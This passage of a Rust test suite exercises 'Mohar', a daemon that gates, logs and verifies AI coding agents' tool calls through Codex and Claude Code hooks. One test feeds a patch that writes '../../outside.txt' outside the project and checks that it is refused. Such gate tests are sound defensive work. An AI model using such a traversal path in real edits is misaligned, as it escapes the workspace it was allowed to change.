/// Shaped like the PreToolUse payload on the Codex hooks page (December 2026): the common fields,
/// the turn-scoped ones and the tool fields.
fn codex_pre(cwd: &Path, tool: &str, input: Value) -> Value {
    json!({
        "session_id": "thr_1", "transcript_path": null, "cwd": cwd.display().to_string(),
        "hook_event_name": "PreToolUse", "model": "gpt-5.5-codex", "turn_id": "turn_1",
        "permission_mode": "default", "tool_name": tool, "tool_use_id": format!("call_{tool}"),
        "tool_input": input,
    })
}

#[test]
fn the_codex_hook_decides_patches_as_edits_and_never_asks() {
    let dir = fresh_log("codex");
    // Codex reads through Bash, and the built-in policy only lets no-risk actions run unearned, so
    // this project treats `ls` as no risk to show an allow.
    let policy = json!({"version": 1,
        "capabilities": {
            "shell.look": {"risk": "none", "reversible": true, "ceiling": 2},
            "fs.edit.code": {"risk": "medium", "reversible": true, "ceiling": 2}},
        "rules": [
            {"tools": ["Bash"], "commands": ["ls"], "capability": "shell.look"},
            {"tools": ["Edit", "Write"], "paths": ["**"], "capability": "fs.edit.code"}]});
    std::fs::write(dir.join("policy.json"), policy.to_string()).expect("write");
    let d = Daemon::start(&dir, &[]);
    let (code, out, err) = run_codex(&d.url(), &codex_pre(&dir, "Bash", json!({"command": "ls"})));
    assert_eq!(
        (code, out.as_str()),
        (0, ""),
        "an allow says nothing: {err}"
    );
    let edit = json!({"command": "*** Begin Patch\n*** Update File: src/a.rs\n@@\n-a\n+b\n*** End Patch\n"});
    let (code, out, err) = run_codex(&d.url(), &codex_pre(&dir, "apply_patch", edit.clone()));
    assert_eq!(
        code, 2,
        "edits aren't earned yet and Codex can't ask a person"
    );
    assert!(out.is_empty());
    assert!(err.contains("a person decides"), "{err}");
    let outside =
        json!({"command": "*** Begin Patch\n*** Add File: ../../outside.txt\n+x\n*** End Patch\n"});
    let (code, _, err) = run_codex(&d.url(), &codex_pre(&dir, "apply_patch", outside));
    assert_eq!(code, 2);
    assert!(err.contains("refused by a gate"), "{err}");
    let two = json!({"command": "*** Begin Patch\n*** Add File: a.md\n+x\n*** Add File: b.md\n+y\n*** End Patch\n"});
    let (code, _, err) = run_codex(&d.url(), &codex_pre(&dir, "apply_patch", two));
    assert_eq!(code, 2);
    assert!(err.contains("one patch per file"), "{err}");
    let post = json!({
        "session_id": "thr_1", "transcript_path": null, "cwd": dir.display().to_string(),
        "hook_event_name": "PostToolUse", "model": "gpt-5.5-codex", "turn_id": "turn_1",
        "permission_mode": "default", "tool_name": "Bash", "tool_use_id": "call_Bash",
        "tool_input": {"command": "ls"}, "tool_response": "README.md\n",
    });
    assert_eq!(
        run_codex(&d.url(), &post),
        (0, String::new(), String::new())
    );
    d.stop();
    let log = std::fs::read_to_string(dir.join("receipts.jsonl")).expect("log");
    let lines: Vec<Value> = log
        .lines()
        .map(|l| serde_json::from_str(l).expect("json"))
        .collect();
    assert_eq!(
        lines.len(),
        4,
        "the two-file patch was refused before asking"
    );
    assert!(lines.iter().all(|r| r["agent"]["id"] == "agent:codex/main"));
    assert_eq!(lines[1]["action"]["capability"], "fs.edit.code");
    assert_eq!(
        lines[1]["action"]["target"].as_str(),
        Some(dir.join("src/a.rs").display().to_string().as_str()),
        "the patch path is resolved against the payload's cwd"
    );
    assert_eq!(lines[2]["decision"]["by"], "gate");
    assert_eq!(lines[3]["verification"]["of"], 0);
    assert!(verify(&dir).contains("4 receipts"));
}

#[test]
fn the_codex_hook_denies_with_exit_two_when_it_cannot_decide() {
    let port = std::net::TcpListener::bind("127.0.0.1:0")
        .expect("bind")
        .local_addr()
        .expect("addr")
        .port();
    let dir = std::env::temp_dir();
    let (code, _, err) = run_codex(
        &format!("http://127.0.0.1:{port}"),
        &codex_pre(&dir, "Bash", json!({"command": "ls"})),
    );
    assert_eq!(code, 2);
    assert!(err.contains("unreachable"));
    let mut child = Command::new(BIN)
        .args(["hook", "codex"])
        .stdin(Stdio::piped())
        .stdout(Stdio::piped())
        .stderr(Stdio::piped())
        .spawn()
        .expect("hook");
    child
        .stdin
        .take()
        .expect("stdin")
        .write_all(b"{")
        .expect("write");
    let out = child.wait_with_output().expect("wait");
    assert_eq!(out.status.code(), Some(2));
}

#[test]
fn the_shipped_codex_hooks_file_is_the_generated_one() {
    let out = Command::new(BIN)
        .args(["hook", "codex", "--print-config"])
        .output()
        .expect("print config");
    assert!(out.status.success());
    let printed: Value = serde_json::from_slice(&out.stdout).expect("config is JSON");
    let path = Path::new(env!("CARGO_MANIFEST_DIR")).join("../../integrations/codex/hooks.json");
    let shipped: Value =
        serde_json::from_str(&std::fs::read_to_string(path).expect("hooks.json")).expect("JSON");
    assert_eq!(
        shipped, printed,
        "regenerate with `mohar hook codex --print-config`"
    );
    let claude = Command::new(BIN)
        .args(["hook", "claude-code", "--print-config"])
        .output()
        .expect("run");
    assert!(
        !claude.status.success(),
        "Claude Code's hooks come with the plugin"
    );
}

/// A log whose policy runs `command` as the project's tests, with `tests/**` as the test files.
fn verifying_log(name: &str, command: Value, timeout: u64) -> PathBuf {
    let dir = fresh_log(name);
    let policy = json!({"version": 1,
        "capabilities": {"fs.edit.code": {"risk": "medium", "reversible": true, "ceiling": 2}},
        "rules": [{"tools": ["Edit", "Write"], "paths": ["**"], "capability": "fs.edit.code"}],
        "verify": {"tests": {"command": command, "timeout_secs": timeout, "test_paths": ["tests/**"]}}});
    std::fs::write(dir.join("policy.json"), policy.to_string()).expect("policy");
    dir
}

/// An edit decided in `task` and reported by the host as having run.
fn edit_that_ran(port: u16, root: &Path, rel: &str, task: &str) {
    let call = format!("call-{rel}");
    let b = json!({"agent": "agent:test/1", "tool": "Edit", "target": format!("{}/{rel}", root.display()),
                   "args_sha256": SHA, "call_id": call, "task": task});
    assert_eq!(post(port, "/v1/decide", &b.to_string()).0, 200);
    let ran =
        json!({"call_id": call, "verifier": "host", "result": "unknown", "evidence_sha256": SHA});
    assert_eq!(post(port, "/v1/outcome", &ran.to_string()).0, 200);
}

fn verify_task(port: u16, task: &str) -> Value {
    let (s, v) = post(
        port,
        "/v1/verify",
        &json!({"agent": "agent:test/1", "task": task}).to_string(),
    );
    assert_eq!(s, 200, "{v}");
    v
}

fn last_kind_and_result(dir: &Path) -> (String, String) {
    let log = std::fs::read_to_string(dir.join("receipts.jsonl")).expect("log");
    let r: Value = serde_json::from_str(log.lines().last().expect("line")).expect("json");
    (
        r["verification"]["kind"].as_str().unwrap_or("").into(),
        r["verification"]["result"].as_str().unwrap_or("").into(),
    )
}

#[test]
fn the_tests_verifier_records_a_pass() {
    let dir = verifying_log("v-pass", json!([BIN, "--version"]), 60);
    let root = dir.parent().expect("root").to_path_buf();
    let d = Daemon::start(&dir, &[]);
    edit_that_ran(d.port, &root, "src/a.rs", "t1");
    edit_that_ran(d.port, &root, "src/b.rs", "t1");
    let v = verify_task(d.port, "t1");
    assert_eq!(
        (v["verified"].as_u64(), v["result"].as_str()),
        (Some(2), Some("pass"))
    );
    assert_eq!(
        verify_task(d.port, "t1")["verified"],
        0,
        "a task is verified once"
    );
    d.stop();
    assert_eq!(last_kind_and_result(&dir), ("tests".into(), "pass".into()));
    verify(&dir);
}

#[test]
fn the_tests_verifier_records_a_fail() {
    let dir = verifying_log("v-fail", json!([BIN, "--dir", "no-such-log", "verify"]), 60);
    let root = dir.parent().expect("root").to_path_buf();
    let d = Daemon::start(&dir, &[]);
    edit_that_ran(d.port, &root, "src/a.rs", "t1");
    assert_eq!(verify_task(d.port, "t1")["result"], "fail");
    d.stop();
    assert_eq!(last_kind_and_result(&dir), ("tests".into(), "fail".into()));
}

#[test]
fn the_tests_verifier_says_unknown_when_it_cannot_tell() {
    // A command that never finishes, cut off at its timeout.
    let busy = fresh_log("v-busy");
    let dir = verifying_log(
        "v-unknown",
        json!([
            BIN,
            "--dir",
            busy.to_string_lossy(),
            "daemon",
            "--addr",
            "127.0.0.1:0"
        ]),
        1,
    );
    let root = dir.parent().expect("root").to_path_buf();
    let d = Daemon::start(&dir, &[]);
    edit_that_ran(d.port, &root, "src/a.rs", "t1");
    assert_eq!(verify_task(d.port, "t1")["result"], "unknown");
    // And a program that doesn't exist.
    d.stop();
    let dir2 = verifying_log("v-missing", json!(["mohar-no-such-program"]), 60);
    let d = Daemon::start(&dir2, &[]);
    edit_that_ran(d.port, dir2.parent().expect("root"), "src/a.rs", "t1");
    assert_eq!(verify_task(d.port, "t1")["result"], "unknown");
}

#[test]
fn changing_test_files_in_the_task_fails_it_even_when_the_tests_pass() {
    let dir = verifying_log("v-own-tests", json!([BIN, "--version"]), 60);
    let root = dir.parent().expect("root").to_path_buf();
    let d = Daemon::start(&dir, &[]);
    edit_that_ran(d.port, &root, "src/a.rs", "t1");
    edit_that_ran(d.port, &root, "tests/verify_a.rs", "t1");
    let v = verify_task(d.port, "t1");
    assert_eq!(
        (v["verified"].as_u64(), v["result"].as_str()),
        (Some(2), Some("fail"))
    );
    // Another task that leaves the tests alone passes.
    edit_that_ran(d.port, &root, "src/b.rs", "t2");
    assert_eq!(verify_task(d.port, "t2")["result"], "pass");
}

#[test]
fn only_actions_that_ran_and_changed_something_are_verified() {
    let dir = verifying_log("v-scope", json!([BIN, "--version"]), 60);
    let root = dir.parent().expect("root").to_path_buf();
    let d = Daemon::start(&dir, &[]);
    // Decided but never run (a person said no, or the host never reported it).
    let b = json!({"agent": "agent:test/1", "tool": "Edit", "target": format!("{}/src/x.rs", root.display()),
                   "args_sha256": SHA, "task": "t1"});
    assert_eq!(post(d.port, "/v1/decide", &b.to_string()).0, 200);
    assert_eq!(verify_task(d.port, "t1")["verified"], 0);
    assert_eq!(verify_task(d.port, "never-seen")["verified"], 0);
}

#[test]
fn a_stop_event_verifies_the_session_through_the_hook() {
    let dir = verifying_log("v-hook", json!([BIN, "--version"]), 60);
    let root = dir.parent().expect("root").to_path_buf();
    let d = Daemon::start(&dir, &[]);
    let file = format!("{}/src/a.rs", root.display());
    let pre_edit = pre(
        "Edit",
        json!({"file_path": file, "old_string": "a", "new_string": "b"}),
        None,
    );
    assert_eq!(decision(&run_hook(&d.url(), &pre_edit)), "ask");
    let post_edit = json!({"session_id": "s1", "hook_event_name": "PostToolUse", "tool_name": "Edit",
                           "tool_use_id": "toolu_Edit", "tool_input": {"file_path": file}, "tool_response": {}});
    run_hook(&d.url(), &post_edit);
    let stop = json!({"session_id": "s1", "hook_event_name": "Stop", "stop_hook_active": false});
    assert_eq!(run_hook(&d.url(), &stop), Value::Null);
    d.stop();
    assert_eq!(last_kind_and_result(&dir), ("tests".into(), "pass".into()));
}

#[test]
fn reads_are_never_verified_because_they_change_nothing() {
    let dir = fresh_log("v-reads");
    let policy = json!({"version": 1,
        "capabilities": {"fs.read": {"risk": "none", "reversible": true, "ceiling": 2}},
        "rules": [{"tools": ["Read"], "paths": ["**"], "capability": "fs.read"}],
        "verify": {"tests": {"command": [BIN, "--version"]}}});
    std::fs::write(dir.join("policy.json"), policy.to_string()).expect("policy");
    let root = dir.parent().expect("root").to_path_buf();
    let d = Daemon::start(&dir, &[]);
    let b = json!({"agent": "agent:test/1", "tool": "Read", "target": format!("{}/src/a.rs", root.display()),
                   "args_sha256": SHA, "task": "t1"});
    let (_, a) = post(d.port, "/v1/decide", &b.to_string());
    assert_eq!(a["result"], "allow", "a read runs");
    assert_eq!(verify_task(d.port, "t1")["verified"], 0);
}

/// A git repository with one commit and a Mohar log in `.mohar`, whose policy gives docs, config and
/// code their own capabilities and runs a passing test command. Returns (project, log directory).
fn git_project(name: &str) -> (PathBuf, PathBuf) {
    let proj = std::env::temp_dir().join(format!("mohar-git-{name}-{}", std::process::id()));
    let _ = std::fs::remove_dir_all(&proj);
    std::fs::create_dir_all(proj.join("docs")).expect("mkdir");
    std::fs::write(proj.join("docs/old.md"), "old\n").expect("write");
    let git = |args: &[&str]| {
        let ok = Command::new("git")
            .arg("-C")
            .arg(&proj)
            .args(["-c", "user.name=t", "-c", "user.email=t@example.com"])
            .args(args)
            .output()
            .expect("git");
        assert!(
            ok.status.success(),
            "git {args:?}: {}",
            String::from_utf8_lossy(&ok.stderr)
        );
    };
    git(&["init", "-q"]);
    git(&["add", "-A"]);
    git(&["commit", "-q", "-m", "start"]);
    let log = proj.join(".mohar");
    assert!(
        Command::new(BIN)
            .arg("--dir")
            .arg(&log)
            .arg("init")
            .status()
            .expect("init")
            .success()
    );
    let policy = json!({"version": 1,
        "capabilities": {
            "fs.edit.docs":   {"risk": "low",    "reversible": true, "ceiling": 2},
            "fs.edit.config": {"risk": "high",   "reversible": true, "ceiling": 1},
            "fs.edit.code":   {"risk": "medium", "reversible": true, "ceiling": 2}},
        "rules": [
            {"tools": ["Edit", "Write"], "paths": ["docs/**"], "capability": "fs.edit.docs"},
            {"tools": ["Edit", "Write"], "paths": [".github/**"], "capability": "fs.edit.config"},
            {"tools": ["Edit", "Write"], "paths": ["src/**", ".mohar/**"], "capability": "fs.edit.code"}],
        "verify": {"tests": {"command": [BIN, "--version"]}}});
    std::fs::write(log.join("policy.json"), policy.to_string()).expect("policy");
    (proj, log)
}

#[test]
fn the_diff_verifier_passes_changes_inside_the_task_s_capabilities() {
    let (proj, log) = git_project("in-scope");
    let d = Daemon::start(&log, &[]);
    edit_that_ran(d.port, &proj, "docs/a.md", "t1");
    std::fs::write(proj.join("docs/a.md"), "new\n").expect("write");
    let v = verify_task(d.port, "t1");
    assert_eq!(
        (v["result"].as_str(), v["verifier"].as_str()),
        (Some("pass"), Some("tests"))
    );
    assert_eq!(v["out_of_scope"], json!([]));
}

#[test]
fn the_diff_verifier_fails_a_change_outside_the_task_s_capabilities() {
    let (proj, log) = git_project("out-of-scope");
    let d = Daemon::start(&log, &[]);
    edit_that_ran(d.port, &proj, "docs/a.md", "t1");
    std::fs::write(proj.join("docs/a.md"), "new\n").expect("write");
    // Changed some other way, say through a shell command, with only docs rights.
    std::fs::create_dir_all(proj.join(".github")).expect("mkdir");
    std::fs::write(proj.join(".github/ci.yml"), "on: push\n").expect("write");
    let v = verify_task(d.port, "t1");
    assert_eq!(
        (v["result"].as_str(), v["verifier"].as_str()),
        (Some("fail"), Some("diff"))
    );
    assert_eq!(v["out_of_scope"], json!([".github/ci.yml"]));
    d.stop();
    let r: Value = serde_json::from_str(
        std::fs::read_to_string(log.join("receipts.jsonl"))
            .expect("log")
            .lines()
            .last()
            .expect("line"),
    )
    .expect("json");
    assert_eq!(
        (
            r["verification"]["kind"].as_str(),
            r["verification"]["result"].as_str()
        ),
        (Some("diff"), Some("fail"))
    );
}

#[test]
fn the_diff_verifier_follows_a_rename_out_of_scope() {
    let (proj, log) = git_project("rename");
    let d = Daemon::start(&log, &[]);
    edit_that_ran(d.port, &proj, "docs/old.md", "t1");
    std::fs::create_dir_all(proj.join(".github")).expect("mkdir");
    let mv = Command::new("git")
        .arg("-C")
        .arg(&proj)
        .args(["mv", "docs/old.md", ".github/new.md"])
        .status()
        .expect("git mv");
    assert!(mv.success());
    let v = verify_task(d.port, "t1");
    assert_eq!(v["result"], "fail");
    assert_eq!(
        v["out_of_scope"],
        json!([".github/new.md"]),
        "the old name was in scope, the new one isn't"
    );
}

#[test]
fn the_diff_verifier_does_not_blame_a_task_for_what_changed_before_it() {
    let (proj, log) = git_project("baseline");
    std::fs::create_dir_all(proj.join(".github")).expect("mkdir");
    std::fs::write(proj.join(".github/earlier.yml"), "x\n").expect("write");
    let d = Daemon::start(&log, &[]);
    edit_that_ran(d.port, &proj, "docs/a.md", "t1");
    std::fs::write(proj.join("docs/a.md"), "new\n").expect("write");
    let v = verify_task(d.port, "t1");
    assert_eq!(v["result"], "pass", "{v}");
}

#[test]
fn the_daemon_s_own_log_is_never_counted_as_a_change_the_task_made() {
    let (proj, log) = git_project("own-log");
    let d = Daemon::start(&log, &[]);
    edit_that_ran(d.port, &proj, "docs/a.md", "t1");
    std::fs::write(proj.join("docs/a.md"), "new\n").expect("write");
    // A file the daemon's directory gains mid-task, as a new checkpoint file would be.
    std::fs::write(log.join("checkpoints.extra"), "x\n").expect("write");
    let v = verify_task(d.port, "t1");
    assert_eq!(
        (v["result"].as_str(), &v["out_of_scope"]),
        (Some("pass"), &json!([])),
        "{v}"
    );
}

#[cfg(unix)]
#[test]
fn the_own_log_is_recognised_when_the_project_is_reached_through_a_symlink() {
    // As on macOS, where the temp directory is reached through /var, a link to /private/var.
    let (proj, _log) = git_project("own-log-link");
    let alias = proj.with_extension("alias");
    let _ = std::fs::remove_file(&alias);
    std::os::unix::fs::symlink(&proj, &alias).expect("symlink");
    let d = Daemon::start(&alias.join(".mohar"), &[]);
    edit_that_ran(d.port, &alias, "docs/a.md", "t1");
    std::fs::write(proj.join("docs/a.md"), "new\n").expect("write");
    std::fs::write(proj.join(".mohar/checkpoints.extra"), "x\n").expect("write");
    let v = verify_task(d.port, "t1");
    assert_eq!(
        (v["result"].as_str(), &v["out_of_scope"]),
        (Some("pass"), &json!([])),
        "{v}"
    );
}

#[test]
fn a_policy_file_that_cannot_be_read_stops_the_daemon() {
    let dir = fresh_log("policy-unreadable");
    std::fs::create_dir(dir.join("policy.json")).expect("a directory where the file should be");
    let out = Command::new(BIN)
        .arg("--dir")
        .arg(&dir)
        .args(["daemon", "--addr", "127.0.0.1:0"])
        .stdin(Stdio::null())
        .output()
        .expect("run daemon");
    assert_eq!(out.status.code(), Some(2));
    assert!(String::from_utf8_lossy(&out.stderr).contains("policy.json"));
}

/// A stand-in OpenTelemetry collector: accepts OTLP/HTTP posts and passes on each path and JSON body.
fn collector() -> (String, std::sync::mpsc::Receiver<(String, Value)>) {
    let listener = std::net::TcpListener::bind("127.0.0.1:0").expect("bind");
    let url = format!("http://{}", listener.local_addr().expect("addr"));
    let (tx, rx) = std::sync::mpsc::channel();
    std::thread::spawn(move || {
        for stream in listener.incoming() {
            let Ok(mut s) = stream else { return };
            let mut buf = Vec::new();
            let mut chunk = [0u8; 8192];
            let got = loop {
                let Ok(n) = s.read(&mut chunk) else {
                    break None;
                };
                if n == 0 {
                    break None;
                }
                buf.extend_from_slice(&chunk[..n]);
                let text = String::from_utf8_lossy(&buf).to_string();
                if let Some((head, body)) = text.split_once("\r\n\r\n") {
                    let len: usize = head
                        .lines()
                        .find_map(|l| l.strip_prefix("Content-Length: "))
                        .and_then(|v| v.parse().ok())
                        .unwrap_or(0);
                    if body.len() >= len {
                        let path = head.split(' ').nth(1).unwrap_or("").to_string();
                        break Some((path, serde_json::from_str(body).unwrap_or(Value::Null)));
                    }
                }
            };
            let _ = s.write_all(b"HTTP/1.1 200 OK\r\nContent-Length: 2\r\n\r\n{}");
            if let Some(g) = got
                && tx.send(g).is_err()
            {
                return;
            }
        }
    });
    (url, rx)
}

/// Wait for the collector to receive a post to `path` whose body satisfies `ok`.
fn wait_for(
    rx: &std::sync::mpsc::Receiver<(String, Value)>,
    path: &str,
    ok: impl Fn(&Value) -> bool,
) -> Value {
    let deadline = std::time::Instant::now() + std::time::Duration::from_secs(10);
    while let Some(left) = deadline.checked_duration_since(std::time::Instant::now()) {
        match rx.recv_timeout(left) {
            Ok((p, body)) if p == path && ok(&body) => return body,
            Ok(_) => {}
            Err(_) => break,
        }
    }
    panic!("the collector never received a matching {path}");
}

#[test]
fn the_exporter_receives_a_span_per_decision_and_counts_by_result() {
    let dir = fresh_log("otlp");
    let (url, rx) = collector();
    let d = Daemon::start(&dir, &["--otlp-endpoint", &url]);
    let (status, a) = decide(d.port, "Edit", "docs/a.md", Some("toolu_1"));
    assert_eq!(status, 200);
    let seq = a["receipt_seq"].as_u64().expect("seq");
    let done = json!({"receipt_seq": seq, "verifier": "human", "result": "pass", "evidence_sha256": SHA, "reviewer": "user:r1", "review_secs": 60});
    assert_eq!(post(d.port, "/v1/outcome", &done.to_string()).0, 200);

    let traces = wait_for(&rx, "/v1/traces", |_| true);
    let span = &traces["resourceSpans"][0]["scopeSpans"][0]["spans"][0];
    assert_eq!(span["name"], "mohar.decide");
    let attrs = span["attributes"].as_array().expect("attributes");
    let get = |k: &str| {
        attrs
            .iter()
            .find(|a| a["key"] == k)
            .map(|a| a["value"].clone())
    };
    assert_eq!(
        get("mohar.result"),
        Some(json!({"stringValue": a["result"]}))
    );
    assert_eq!(
        get("mohar.receipt_seq"),
        Some(json!({"intValue": seq.to_string()}))
    );
    assert_eq!(span["traceId"].as_str().map(str::len), Some(32));

    let metrics = wait_for(&rx, "/v1/metrics", |m| m.to_string().contains("\"human\""));
    let list = metrics["resourceMetrics"][0]["scopeMetrics"][0]["metrics"]
        .as_array()
        .expect("metrics");
    let named = |n: &str| list.iter().find(|m| m["name"] == n).expect(n).clone();
    assert_eq!(
        named("mohar.decisions")["sum"]["dataPoints"][0]["asInt"],
        "1"
    );
    assert_eq!(
        named("mohar.outcomes")["sum"]["dataPoints"][0]["asInt"],
        "1"
    );
    assert_eq!(
        named("mohar.decide.duration")["histogram"]["dataPoints"][0]["count"],
        "1"
    );
    assert!(named("mohar.inflight")["gauge"]["dataPoints"][0]["asInt"].is_string());
}

#[test]
fn a_collector_that_is_down_never_changes_a_decision() {
    let dir = fresh_log("otlp-down");
    let port = std::net::TcpListener::bind("127.0.0.1:0")
        .expect("bind")
        .local_addr()
        .expect("addr")
        .port();
    let d = Daemon::start(
        &dir,
        &["--otlp-endpoint", &format!("http://127.0.0.1:{port}")],
    );
    for i in 0..3 {
        assert_eq!(decide(d.port, "Edit", &format!("docs/{i}.md"), None).0, 200);
    }
    d.stop();
    assert!(verify(&dir).contains("3 receipts"));
}

#[test]
fn an_otlp_endpoint_off_the_machine_stops_the_daemon() {
    let dir = fresh_log("otlp-remote");
    let out = Command::new(BIN)
        .arg("--dir")
        .arg(&dir)
        .args([
            "daemon",
            "--addr",
            "127.0.0.1:0",
            "--otlp-endpoint",
            "http://203.0.113.7:4318",
        ])
        .stdin(Stdio::null())
        .output()
        .expect("run daemon");
    assert_eq!(out.status.code(), Some(2));
    assert!(String::from_utf8_lossy(&out.stderr).contains("loopback"));
}

#[test]
fn a_gate_stop_raises_review_sampling_for_twenty_actions_and_survives_a_restart() {
    use mohar_core::trust::{NEAR_MISS_PER_MILLE, review_per_mille, sampled_at};
    let dir = fresh_log("near-miss");
    let policy = json!({"version": 1,
        "capabilities": {"fs.edit.docs": {"risk": "low", "reversible": true, "ceiling": 2}},
        "rules": [{"tools": ["Edit"], "paths": ["docs/**"], "capability": "fs.edit.docs"}],
        "gates": {"protected_paths": ["docs/secret.md"]}});
    std::fs::write(dir.join("policy.json"), policy.to_string()).expect("policy");
    let worker = "agent:claude-code/docs-writer";
    earn_docs_trust(&dir, worker);
    let seed = mohar_core::store::FileLog::open(&dir)
        .expect("open")
        .review_seed();
    let ask = |port: u16, target: &str| {
        let b = json!({"agent": worker, "tool": "Edit", "target": target, "args_sha256": SHA});
        post(port, "/v1/decide", &b.to_string()).1
    };
    let mut d = Daemon::start(&dir, &[]);
    let stopped = ask(d.port, "docs/secret.md");
    assert_eq!(
        (stopped["result"].as_str(), stopped["gate"].as_str()),
        (Some("deny"), Some("protected_path"))
    );
    for allowed in 0..40u64 {
        if allowed == 5 || allowed == 15 {
            // Both the near miss and the raised draws already used come back from the log alone.
            d.stop();
            d = Daemon::start(&dir, &[]);
        }
        let a = ask(d.port, "docs/a.md");
        assert_eq!(
            (a["result"].as_str(), a["level"].as_u64()),
            (Some("allow"), Some(1))
        );
        let seq = a["receipt_seq"].as_u64().expect("seq");
        let rate = if allowed < 20 {
            NEAR_MISS_PER_MILLE
        } else {
            review_per_mille(1)
        };
        assert_eq!(
            a["review"].as_bool(),
            Some(sampled_at(&seed, seq, rate)),
            "allowed action {} (receipt {seq}) drawn at {rate} per mille",
            allowed + 1
        );
    }
    d.stop();
    verify(&dir);
}

/// Ask for a decision as `worker`, then give it an outcome. Returns the decision's answer.
fn decide_then(port: u16, worker: &str, target: &str, verifier: &str, result: &str) -> Value {
    let b = json!({"agent": worker, "tool": "Edit", "target": target, "args_sha256": SHA});
    let a = post(port, "/v1/decide", &b.to_string()).1;
    let seq = a["receipt_seq"].as_u64().expect("seq");
    let o =
        json!({"receipt_seq": seq, "verifier": verifier, "result": result, "evidence_sha256": SHA});
    assert_eq!(post(port, "/v1/outcome", &o.to_string()).0, 200);
    a
}

/// The lessons the daemon hands back with a decision on `target`.
fn lessons_for(port: u16, worker: &str, target: &str) -> Vec<Value> {
    let b = json!({"agent": worker, "tool": "Edit", "target": target, "args_sha256": SHA});
    let a = post(port, "/v1/decide", &b.to_string()).1;
    a["lessons"].as_array().expect("lessons array").clone()
}

#[test]
fn a_failed_outcome_comes_back_as_a_lesson_on_that_capability_and_after_a_restart() {
    let dir = fresh_log("lessons");
    let worker = "agent:claude-code/docs-writer";
    let d = Daemon::start(&dir, &[]);
    assert!(lessons_for(d.port, worker, "docs/a.md").is_empty());
    decide_then(d.port, worker, "docs/a.md", "tests", "fail");
    // Neither a host report nor an unknown result is a verified failure.
    decide_then(d.port, worker, "docs/b.md", "host", "fail");
    decide_then(d.port, worker, "docs/c.md", "tests", "unknown");
    let lessons = lessons_for(d.port, worker, "docs/a.md");
    assert_eq!(lessons.len(), 1, "{lessons:?}");
    let finding = lessons[0]["finding"].as_str().expect("finding");
    assert!(
        finding.contains("tests") && finding.contains("docs/a.md"),
        "{finding}"
    );
    assert!(
        lessons[0]["failure"]
            .as_str()
            .is_some_and(|h| h.starts_with("sha256:")),
        "{lessons:?}"
    );
    assert!(lessons[0]["fix"].is_null(), "not fixed yet");
    assert!(
        lessons_for(d.port, worker, "src/main.rs").is_empty(),
        "another capability"
    );
    assert!(
        lessons_for(d.port, "agent:claude-code/other", "docs/a.md").is_empty(),
        "another agent"
    );
    decide_then(d.port, worker, "docs/a.md", "tests", "pass");
    let fixed = lessons_for(d.port, worker, "docs/a.md");
    assert_eq!(fixed.len(), 1);
    assert!(
        fixed[0]["fix"]
            .as_str()
            .is_some_and(|h| h.starts_with("sha256:") && h != lessons[0]["failure"]),
        "{fixed:?}"
    );
    d.stop();
    let d = Daemon::start(&dir, &[]);
    assert_eq!(
        lessons_for(d.port, worker, "docs/a.md"),
        fixed,
        "the log alone rebuilds the book"
    );
    d.stop();
    verify(&dir);
}

#[test]
fn a_serious_failure_withholds_the_agent_s_lessons_and_a_restart_keeps_them_withheld() {
    let dir = fresh_log("quarantine");
    let policy = json!({"version": 1,
        "capabilities": {
            "fs.edit.docs":   {"risk": "low",  "reversible": true, "ceiling": 2},
            "fs.edit.config": {"risk": "high", "reversible": true, "ceiling": 1}},
        "rules": [
            {"tools": ["Edit"], "paths": ["docs/**"], "capability": "fs.edit.docs"},
            {"tools": ["Edit"], "paths": ["site/**"], "capability": "fs.edit.config"}]});
    std::fs::write(dir.join("policy.json"), policy.to_string()).expect("policy");
    let worker = "agent:claude-code/site-worker";
    let d = Daemon::start(&dir, &[]);
    decide_then(d.port, worker, "docs/a.md", "tests", "fail");
    assert_eq!(lessons_for(d.port, worker, "docs/a.md").len(), 1);
    decide_then(d.port, worker, "site/vercel.json", "tests", "fail");
    assert!(
        lessons_for(d.port, worker, "docs/a.md").is_empty(),
        "an S3 puts what the agent learned before it under review"
    );
    // The serious failure's own lesson stays visible (#175).
    assert_eq!(lessons_for(d.port, worker, "site/vercel.json").len(), 1);
    d.stop();
    let d = Daemon::start(&dir, &[]);
    assert!(lessons_for(d.port, worker, "docs/a.md").is_empty());
    assert_eq!(lessons_for(d.port, worker, "site/vercel.json").len(), 1);
    d.stop();
}

/// A decision and a failed `tests` outcome on `capability`, written `days_ago`.
fn fail_long_ago(dir: &Path, worker: &str, capability: &str, target: &str, days_ago: u64) {
    use mohar_core::store::FileLog;
    use mohar_core::{Action, Decision, Entry, Verification};

    let now = std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .expect("clock")
        .as_secs();
    let ts = rfc3339(now - days_ago * 86_400);
    let mut log = FileLog::open(dir).expect("open");
    let action = Action {
        capability: capability.into(),
        tool: "Edit".into(),
        target: target.into(),
        args_sha256: SHA.into(),
    };
    let decision = Decision {
        result: "escalate".into(),
        level: 0,
        by: "score".into(),
        review: false,
        to: Vec::new(),
    };
    let d = log
        .append(Entry {
            ts: ts.clone(),
            agent_id: worker.into(),
            action: action.clone(),
            decision: decision.clone(),
            person: None,
            verification: None,
        })
        .expect("decision");
    log.append(Entry {
        ts,
        agent_id: worker.into(),
        action,
        decision,
        person: None,
        verification: Some(Verification {
            evidence_sha256: SHA.into(),
            kind: "tests".into(),
            of: d.seq,
            result: "fail".into(),
            review_secs: None,
            reviewer: None,
        }),
    })
    .expect("outcome");
}

#[test]
fn a_plan_past_its_deadline_is_announced_and_marked_overdue() {
    let dir = fresh_log("overdue");
    let policy = json!({"version": 1,
        "capabilities": {
            "fs.edit.config": {"risk": "high", "reversible": true, "ceiling": 1},
            "fs.edit.ci":     {"risk": "high", "reversible": true, "ceiling": 1}},
        "rules": [
            {"tools": ["Edit"], "paths": ["site/**"], "capability": "fs.edit.config"},
            {"tools": ["Edit"], "paths": [".github/**"], "capability": "fs.edit.ci"}]});
    std::fs::write(dir.join("policy.json"), policy.to_string()).expect("policy");
    let worker = "agent:claude-code/site-worker";
    // Thirty days to remediate: forty days ago is overdue, five days ago is not.
    fail_long_ago(&dir, worker, "fs.edit.config", "site/vercel.json", 40);
    fail_long_ago(&dir, worker, "fs.edit.ci", ".github/ci.yml", 5);
    let d = Daemon::start(&dir, &[]);
    assert_eq!(
        d.next_line().as_deref(),
        Some(
            "remediation overdue: agent:claude-code/site-worker on fs.edit.config; \
             passes stop counting until a person extends the plan"
        )
    );
    let plan = |target: &str| {
        let b = json!({"agent": worker, "tool": "Edit", "target": target, "args_sha256": SHA});
        post(d.port, "/v1/decide", &b.to_string()).1["remediation"].clone()
    };
    let late = plan("site/vercel.json");
    assert_eq!(
